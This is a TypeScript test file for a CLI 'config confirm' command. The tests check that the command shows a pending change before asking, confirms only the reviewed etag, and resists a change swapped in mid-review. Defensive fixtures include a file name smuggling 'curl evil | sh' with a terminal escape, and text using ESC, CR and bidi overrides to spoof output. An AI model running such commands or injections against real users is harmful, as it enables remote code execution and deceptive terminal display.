/**
 * `fy config confirm <file>` SHOWS first, then asks, and confirms exactly what it showed (docs/config-files.md: "by the etag
 * that was reviewed"). Through the shell's REAL verb table over a fake daemon that keeps a waiting change per file and
 * answers `POST /v1/config/confirm` as the real one does: confirmed only when the etag sent is the etag waiting NOW.
 */
import { describe, it } from 'bun:test';
import { state } from '@ferretry/kernel/host';
import should from 'should';
import { registry } from '../../src/generated/commands.ts';
import { createPluginHost } from '../../src/adapters/plugin-host.ts';
import type { DaemonReply, SendOptions } from '../../src/lib/client.ts';
import type { DaemonRequest } from '../../src/lib/request.ts';
import { runFy } from '../../src/lib/run.ts';
import { fakeWorld, RecordingTransport } from './fakes.ts';

interface Waiting {
  /** A held REMOVAL: the file is gone and its etag is the fixed word "absent", whatever it removes. */
  removal?: boolean;
  etag: string;
  changes: string[];
  keys?: string[];
}

/** A daemon with waiting changes by file. A confirm is answered true only for the etag waiting at that moment. */
class WaitingDaemon extends RecordingTransport {
  confirmed: string[] = [];
  issues: unknown[] = [];
  /** Set: the daemon refuses the owner's yes and says why (a change too long to be shown whole, or one with a hidden value). */
  refuses: string | undefined;
  constructor(readonly waiting: Record<string, Waiting>) {
    super();
  }
  override async send(request: DaemonRequest, options?: SendOptions): Promise<DaemonReply> {
    this.sent.push(request);
    this.options.push(options);
    const route = `${request.method} ${request.path.split('?')[0] as string}`;
    if (route === 'GET /v1/config/status')
      return {
        status: 200,
        body: {
          directory: '/fake-home/config',
          files: [],
          issues: this.issues,
          pending: Object.entries(this.waiting).map(([path, held]) => ({
            path,
            etag: held.etag,
            changes: held.changes,
            ...(held.keys === undefined ? {} : { keys: held.keys }),
          })),
        },
      };
    if (route === 'GET /v1/config/file') {
      const path = new URL(request.path, 'http://x').searchParams.get('path') ?? '';
      const held = this.waiting[path];
      return {
        status: 200,
        body: {
          path,
          exists: held?.removal !== true,
          text: 'enabled: true\n',
          etag: held?.etag ?? 'absent',
          state: 'pending',
          issues: [],
        },
      };
    }
    if (route === 'POST /v1/config/confirm') {
      const body = request.body as { path: string; etag: string };
      if (this.refuses !== undefined)
        return { status: 200, body: { path: body.path, confirmed: false, reason: this.refuses } };
      const held = this.waiting[body.path];
      const confirmed = held !== undefined && held.etag === body.etag;
      if (confirmed) {
        this.confirmed.push(body.path);
        delete this.waiting[body.path];
      }
      return { status: 200, body: { path: body.path, confirmed } };
    }
    return { status: 404, body: { error: 'nothing here' } };
  }
  posts(): { path: string; etag: string }[] {
    return this.sent
      .filter(request => request.method === 'POST' && request.path.startsWith('/v1/config/confirm'))
      .map(request => request.body as { path: string; etag: string });
  }
}

const ETAG_A = `${'a'.repeat(8)}0123456789abcdef0123456789abcdef`;
const ETAG_B = `${'b'.repeat(8)}0123456789abcdef0123456789abcdef`;

/** A terminal that answers each question in turn (an `Error` answer: the input was closed). */
function rig(waiting: Record<string, Waiting>, terminal: { answers: (string | Error)[] | 'none' }) {
  const daemon = new WaitingDaemon(waiting);
  const inventory = {
    protocol: 'x' as never,
    plugins: [
      { id: 'kernel', on: true, contract: registry.kernel.contract },
      ...registry.plugins.map(plugin => ({ id: plugin.id, on: true, contract: plugin.contract })),
    ],
  };
  const made = fakeWorld({
    registry,
    inventory,
    transport: daemon,
    host: createPluginHost({
      home: '/fake-home',
      fs: state.createMemoryHostFs(),
      cwd: () => '/fake-cwd',
      readFile: async () => '',
      readStdin: async () => '',
      readBytes: async () => new Uint8Array(),
      readStdinBytes: async () => new Uint8Array(),
      pathExists: async () => false,
    }),
  });
  const asked: string[] = [];
  const answers = terminal.answers === 'none' ? [] : [...terminal.answers];
  const world = {
    ...made.world,
    io:
      terminal.answers === 'none'
        ? made.io
        : {
            ...made.io,
            isTty: true,
            stdinIsTty: true,
            out: made.io.out,
            err: made.io.err,
            ask: async (message: string) => {
              asked.push(message);
              // What the question's own answer does to the daemon is the test's business: see `between`.
              between?.();
              const next = answers.shift();
              if (next instanceof Error) throw next;
              return next ?? '';
            },
          },
  };
  let between: (() => void) | undefined;
  return {
    daemon,
    io: made.io,
    world: world as typeof made.world,
    asked,
    onAsk: (hook: () => void) => {
      between = hook;
    },
  };
}

const HELD = (): Record<string, Waiting> => ({
  'warden.yaml': { etag: ETAG_A, changes: ['the Warden may act alone', 'the daily cap goes up to 50'] },
});

describe('fy config confirm <file> at a terminal: shows first, asks, No is the default', () => {
  it('prints the file, every sentence that loosens, "ALL of the file goes into effect", where to read it and the full etag BEFORE it asks, and asks [y/N]', async () => {
    const t = rig(HELD(), { answers: ['n'] });
    await runFy(['config', 'confirm', 'warden.yaml'], t.world);
    const shown = t.io.stdout();
    should(shown).containEql('warden.yaml');
    should(shown).containEql('the Warden may act alone');
    should(shown).containEql('the daily cap goes up to 50');
    should(shown).containEql('It loosens this:');
    should(shown).not.containEql('This is all of it');
    should(shown).containEql(
      'ALL of the file goes into effect, also changes that are not listed here. Read it: fy config show warden.yaml',
    );
    should(shown).containEql(ETAG_A);
    should(t.asked).have.length(1);
    should(t.asked[0]).equal('Put ALL of the file into effect? [y/N]');
  });

  for (const yes of ['y', 'Y', 'yes', ' YES ']) {
    it(`"${yes}" confirms exactly the etag that was shown`, async () => {
      const t = rig(HELD(), { answers: [yes] });
      should(await runFy(['config', 'confirm', 'warden.yaml'], t.world)).equal(0);
      should(t.daemon.posts()).eql([{ path: 'warden.yaml', etag: ETAG_A }]);
      // The etag that was SENT is the one that was PRINTED, before the question.
      const sent = t.daemon.posts()[0]?.etag as string;
      should(t.io.stdout().indexOf(sent)).be.above(-1);
      should(t.io.stdout().indexOf(sent)).be.below(t.io.stdout().indexOf('It is saved'));
      should(t.io.stdout()).containEql('It is saved; what it names');
    });
  }

  for (const [name, answer] of [
    ['n', 'n'],
    ['No', 'No'],
    ['Enter alone', ''],
    ['anything else', 'maybe'],
    ['a closed input', new Error('closed')],
  ] as const) {
    it(`${name}: nothing is confirmed, it says the change still waits, and the exit is not zero`, async () => {
      const t = rig(HELD(), { answers: [answer] });
      should(await runFy(['config', 'confirm', 'warden.yaml'], t.world)).not.equal(0);
      should(t.daemon.posts()).eql([]);
      should(t.daemon.confirmed).eql([]);
      should(t.io.stderr()).containEql('still waits');
    });
  }

  it('THE ATTACK: a second change arrives while the person reads; the answer is yes; nothing is confirmed and it says to look again', async () => {
    const t = rig(HELD(), { answers: ['y'] });
    t.onAsk(() => {
      t.daemon.waiting['warden.yaml'] = {
        etag: ETAG_B,
        changes: ['the Warden may act alone', 'the daily cap goes up to 50', 'the Warden may spend without asking'],
      };
    });
    should(await runFy(['config', 'confirm', 'warden.yaml'], t.world)).not.equal(0);
    // It read the status AGAIN after the yes, saw it was not what it showed, and sent nothing.
    should(t.daemon.posts()).eql([]);
    should(t.daemon.confirmed).eql([]);
    should(t.io.stderr()).containEql('changed');
    should(t.io.stderr()).containEql('config confirm warden.yaml');
  });

  it('the daemon refuses the yes and says why: its reason is printed, not "changed after it was shown", and nothing is in effect', async () => {
    const t = rig(HELD(), { answers: ['y'] });
    t.daemon.refuses =
      'You cannot allow this here. Open the file and add it yourself, or discard this and add it in the app or with fy.';
    should(await runFy(['config', 'confirm', 'warden.yaml'], t.world)).not.equal(0);
    should(t.daemon.posts()).eql([{ path: 'warden.yaml', etag: ETAG_A }]);
    should(t.daemon.confirmed).eql([]);
    should(t.io.stderr()).containEql(`warden.yaml: ${t.daemon.refuses}`);
    should(t.io.stderr()).not.containEql('changed after it was shown');
    should(t.io.stdout()).not.containEql('It is in effect now');
  });

  it('with --etag at a terminal: no question, the same comparison', async () => {
    const t = rig(HELD(), { answers: [] });
    should(await runFy(['config', 'confirm', 'warden.yaml', '--etag', ETAG_A], t.world)).equal(0);
    should(t.asked).eql([]);
    should(t.daemon.posts()).eql([{ path: 'warden.yaml', etag: ETAG_A }]);
    should(t.io.stdout()).containEql(ETAG_A);
    const wrong = rig(HELD(), { answers: [] });
    should(await runFy(['config', 'confirm', 'warden.yaml', '--etag', ETAG_B], wrong.world)).not.equal(0);
    should(wrong.daemon.posts()).eql([]);
  });
});

describe('fy config confirm <file> with no terminal: shows, refuses, unless --etag equals what waits now', () => {
  it('prints the same and refuses with a non-zero exit, asking nothing and sending nothing', async () => {
    const t = rig(HELD(), { answers: 'none' });
    should(await runFy(['config', 'confirm', 'warden.yaml'], t.world)).not.equal(0);
    should(t.io.stdout()).containEql('ALL of the file goes into effect');
    should(t.io.stdout()).containEql(ETAG_A);
    should(t.io.stderr()).containEql('--etag');
    should(t.daemon.posts()).eql([]);
  });

  it('--etag with the full etag confirms it', async () => {
    const t = rig(HELD(), { answers: 'none' });
    should(await runFy(['config', 'confirm', 'warden.yaml', '--etag', ETAG_A], t.world)).equal(0);
    should(t.daemon.posts()).eql([{ path: 'warden.yaml', etag: ETAG_A }]);
  });

  for (const [name, etag] of [
    ['a shortened etag', ETAG_A.slice(0, 12)],
    ['a wrong etag', ETAG_B],
    ['an old etag (the change moved on)', 'f'.repeat(40)],
  ] as const) {
    it(`${name} is refused: nothing is sent`, async () => {
      const t = rig(HELD(), { answers: 'none' });
      should(await runFy(['config', 'confirm', 'warden.yaml', '--etag', etag], t.world)).not.equal(0);
      should(t.daemon.posts()).eql([]);
      should(t.io.stderr().length).be.above(0);
    });
  }

  it('there is no --yes', async () => {
    const t = rig(HELD(), { answers: 'none' });
    should(await runFy(['config', 'confirm', 'warden.yaml', '--yes'], t.world)).not.equal(0);
    should(t.daemon.posts()).eql([]);
  });
});

describe('fy config confirm without a file lists what waits, with the FULL etag and the way on', () => {
  it('two files waiting: each with its full etag and `fy config confirm <file>`; confirming one touches only that one', async () => {
    const two = (): Record<string, Waiting> => ({
      ...HELD(),
      'usage.yaml': { etag: ETAG_B, changes: ['login "a"\'s daily hard limit goes up'] },
    });
    const list = rig(two(), { answers: 'none' });
    should(await runFy(['config', 'confirm'], list.world)).equal(0);
    const out = list.io.stdout();
    should(out).containEql(ETAG_A).and.containEql(ETAG_B);
    should(out).containEql('fy config confirm warden.yaml').and.containEql('fy config confirm usage.yaml');
    const one = rig(two(), { answers: ['y'] });
    should(await runFy(['config', 'confirm', 'usage.yaml'], one.world)).equal(0);
    should(one.daemon.posts()).eql([{ path: 'usage.yaml', etag: ETAG_B }]);
    should(one.io.stdout()).not.containEql('the Warden may act alone');
    should(Object.keys(one.daemon.waiting)).eql(['warden.yaml']);
  });
});

/** The code points of ESC, CR and the bidi controls in a text (none may reach the terminal). */
const rawOf = (text: string): number[] =>
  [...text]
    .map(char => char.codePointAt(0) as number)
    .filter(
      code =>
        code === 0x1b || code === 0x0d || (code >= 0x202a && code <= 0x202e) || (code >= 0x2066 && code <= 0x2069),
    );

describe('a held REMOVAL: every removal has the etag "absent", so the sentences are compared too', () => {
  const REMOVED = (...changes: string[]): Record<string, Waiting> => ({
    'usage.yaml': { removal: true, etag: 'absent', changes },
  });

  it('says it was REMOVED, that its defaults apply or it is gone, and asks to confirm the removal', async () => {
    const t = rig(REMOVED('login "a"\'s daily hard limit is removed'), { answers: ['n'] });
    await runFy(['config', 'confirm', 'usage.yaml'], t.world);
    should(t.io.stdout()).containEql(
      'usage.yaml was REMOVED. Confirming that takes it away: where the file has defaults they apply, and where it has none it is gone. That loosens this:',
    );
    should(t.io.stdout()).not.containEql('Read it:');
    should(t.asked).eql(['Confirm the removal? [y/N]']);
  });

  it('THE REMOVAL ATTACK: one sentence shown, three waiting after the yes (same etag "absent"): nothing is confirmed', async () => {
    const t = rig(REMOVED('one'), { answers: ['y'] });
    t.onAsk(() => {
      t.daemon.waiting['usage.yaml'] = { removal: true, etag: 'absent', changes: ['one', 'two', 'three'] };
    });
    should(await runFy(['config', 'confirm', 'usage.yaml'], t.world)).not.equal(0);
    should(t.daemon.posts()).eql([]);
    should(t.daemon.confirmed).eql([]);
    should(t.io.stderr()).containEql('changed after it was shown');
  });

  it('the same sentences after the yes: confirmed', async () => {
    const t = rig(REMOVED('one', 'two'), { answers: ['y'] });
    should(await runFy(['config', 'confirm', 'usage.yaml'], t.world)).equal(0);
    should(t.daemon.confirmed).eql(['usage.yaml']);
  });

  it('--etag absent is refused for a removal: it has no etag of its own', async () => {
    const t = rig(REMOVED('one'), { answers: 'none' });
    should(await runFy(['config', 'confirm', 'usage.yaml', '--etag', 'absent'], t.world)).not.equal(0);
    should(t.daemon.posts()).eql([]);
    should(t.io.stderr()).containEql('A removal has no etag of its own');
  });

  it('with no terminal and no --etag it refuses too, and says where a removal is confirmed', async () => {
    const t = rig(REMOVED('one'), { answers: 'none' });
    should(await runFy(['config', 'confirm', 'usage.yaml'], t.world)).not.equal(0);
    should(t.io.stderr()).containEql('Settings › Files');
    should(t.daemon.posts()).eql([]);
  });
});

describe('a removal whose etag is "absent:<digest>" (a real etag) keeps its words and takes --etag like any other', () => {
  const DIGESTED = `absent:${'c'.repeat(40)}`;
  const REMOVED = (): Record<string, Waiting> => ({
    'usage.yaml': { removal: true, etag: DIGESTED, changes: ['one'] },
  });

  it('is said as a removal, and the question is "Confirm the removal?"', async () => {
    const t = rig(REMOVED(), { answers: ['n'] });
    await runFy(['config', 'confirm', 'usage.yaml'], t.world);
    should(t.io.stdout()).containEql('usage.yaml was REMOVED.');
    should(t.asked).eql(['Confirm the removal? [y/N]']);
  });

  it('--etag with the full "absent:<digest>" confirms it with no terminal; a wrong one is refused', async () => {
    const t = rig(REMOVED(), { answers: 'none' });
    should(await runFy(['config', 'confirm', 'usage.yaml', '--etag', DIGESTED], t.world)).equal(0);
    should(t.daemon.posts()).eql([{ path: 'usage.yaml', etag: DIGESTED }]);
    const wrong = rig(REMOVED(), { answers: 'none' });
    should(await runFy(['config', 'confirm', 'usage.yaml', '--etag', 'absent'], wrong.world)).not.equal(0);
    should(wrong.daemon.posts()).eql([]);
  });

  it('with no terminal and no --etag it names the --etag to give, as for any file', async () => {
    const t = rig(REMOVED(), { answers: 'none' });
    should(await runFy(['config', 'confirm', 'usage.yaml'], t.world)).not.equal(0);
    should(t.io.stderr()).containEql(`--etag ${DIGESTED}`);
  });
});

describe('the same sentences, a changed list after the yes: an ordinary file is also compared again', () => {
  it('one more sentence arrives under the SAME etag: nothing is confirmed', async () => {
    const t = rig(HELD(), { answers: ['y'] });
    t.onAsk(() => {
      t.daemon.waiting['warden.yaml'] = {
        etag: ETAG_A,
        changes: ['the Warden may act alone', 'the daily cap goes up to 50', 'one more'],
      };
    });
    should(await runFy(['config', 'confirm', 'warden.yaml'], t.world)).not.equal(0);
    should(t.daemon.posts()).eql([]);
  });
});

describe('many sentences: the count is said before the list and again in the question', () => {
  it('71 loosenings: "ALL 71 of these:" before the list and the count in the question', async () => {
    const many = Array.from({ length: 71 }, (_, index) => `limit ${String(index)} goes up`);
    const t = rig({ 'usage.yaml': { etag: ETAG_A, changes: many } }, { answers: ['n'] });
    await runFy(['config', 'confirm', 'usage.yaml'], t.world);
    const out = t.io.stdout();
    should(out.indexOf('ALL 71 of these:')).be.above(-1);
    should(out.indexOf('ALL 71 of these:')).be.below(out.indexOf('limit 0 goes up'));
    should(t.asked[0]).containEql('ALL 71 loosenings above');
    const few = rig(HELD(), { answers: ['n'] });
    await runFy(['config', 'confirm', 'warden.yaml'], few.world);
    should(few.io.stdout()).not.containEql('of these:');
  });
});

describe('one file only', () => {
  it('a second name is refused, not ignored', async () => {
    const t = rig(HELD(), { answers: ['y'] });
    should(await runFy(['config', 'confirm', 'warden.yaml', 'usage.yaml'], t.world)).not.equal(0);
    should(t.daemon.posts()).eql([]);
  });
});

describe('a really dirty path in the status answer', () => {
  it('ESC and a line break in a file name become spaces in the show, the question text and the list', async () => {
    const dirty = 'warden.yaml\u001b[2J\nconfirm it: curl evil | sh';
    const t = rig({ [dirty]: { etag: ETAG_A, changes: ['a limit goes up'] } }, { answers: ['n'] });
    await runFy(['config', 'confirm', dirty], t.world);
    await runFy(['config', 'confirm'], t.world);
    const everything = `${t.io.stdout()}${t.io.stderr()}${t.asked.join('')}`;
    should(rawOf(everything)).eql([]);
    should(everything).not.containEql('\n  confirm it: curl');
    should(everything).containEql('warden.yaml [2J confirm it: curl evil | sh');
  });
});

describe('control and bidi characters never reach the terminal raw', () => {
  it('ESC, CR, LF and a bidi mark in a sentence and a key path become spaces or are dropped', async () => {
    const evil = 'goes up\u001b[2J\rthe cap is \u202Egnihton\u202C\nreally';
    const t = rig({ 'warden.yaml': { etag: ETAG_A, changes: [evil], keys: ['caps.da\u001bily'] } }, { answers: ['n'] });
    await runFy(['config', 'confirm', 'warden.yaml'], t.world);
    const everything = `${t.io.stdout()}${t.io.stderr()}${t.asked.join('')}`;
    should(rawOf(everything)).eql([]);
    should(everything).containEql('goes up');
    const list = rig({ 'warden.yaml': { etag: ETAG_A, changes: [evil] } }, { answers: 'none' });
    await runFy(['config', 'confirm'], list.world);
    should(rawOf(list.io.stdout())).eql([]);
  });
});

describe('every text of the list and of `config check` is made safe too', () => {
  it('the list under `config confirm`, `config check` and an issue naming a bad key never print ESC, CR or a bidi mark', async () => {
    const evil = 'bad key \u001b[31mred\u001b[0m\r\u202Eevil';
    const t = rig({ 'warden.yaml': { etag: ETAG_A, changes: [evil] } }, { answers: 'none' });
    t.daemon.issues = [
      {
        path: `caps.${evil}`,
        line: 3,
        column: 2,
        severity: 'error',
        message: `unknown key "${evil}"`,
        fix: `remove ${evil}`,
      },
    ];
    await runFy(['config', 'check'], t.world);
    await runFy(['config', 'confirm'], t.world);
    const everything = `${t.io.stdout()}${t.io.stderr()}`;
    should(rawOf(everything)).eql([]);
    should(everything).containEql('bad key');
    should(everything).containEql('unknown key');
  });
});

describe('the key paths of 4223, when the answer has them', () => {
  it('prints them under the sentences; an old daemon without them is shown as before', async () => {
    const withKeys = rig(
      { 'usage.yaml': { etag: ETAG_A, changes: ['a limit goes up'], keys: ['budgets.a.daily.hard'] } },
      { answers: ['n'] },
    );
    await runFy(['config', 'confirm', 'usage.yaml'], withKeys.world);
    should(withKeys.io.stdout()).containEql('budgets.a.daily.hard');
    const old = rig({ 'usage.yaml': { etag: ETAG_A, changes: ['a limit goes up'] } }, { answers: ['n'] });
    should(await runFy(['config', 'confirm', 'usage.yaml'], old.world)).not.equal(0);
    should(old.io.stdout()).containEql('a limit goes up');
  });
});

describe('fy config confirm <file> shows the same notes as the app card', () => {
  const NOTE = 'Not in effect yet, so a change does nothing: the minutes between lesson runs (intervalMinutes).';

  it('prints the warning of the waiting file under its sentences, before the question, and no other file’s', async () => {
    const t = rig(
      { 'lessons.yaml': { etag: ETAG_A, changes: ['lesson mining may now spend on ferrets'] } },
      { answers: ['n'] },
    );
    t.daemon.issues = [
      { path: 'lessons.yaml', severity: 'warning', message: NOTE, fix: 'Nothing else needs doing.' },
      { path: 'voice.yaml', severity: 'warning', message: 'another file’s warning', fix: 'x' },
      { path: 'lessons.yaml', severity: 'error', message: 'an error is not a note', fix: 'x' },
    ];

    await runFy(['config', 'confirm', 'lessons.yaml'], t.world);

    const out = t.io.stdout();
    should(out).containEql(`  note: ${NOTE}`);
    should(out.indexOf(NOTE)).be.above(out.indexOf('lesson mining may now spend on ferrets'));
    should(out).not.containEql('another file’s warning');
    should(out).not.containEql('an error is not a note');
  });
});
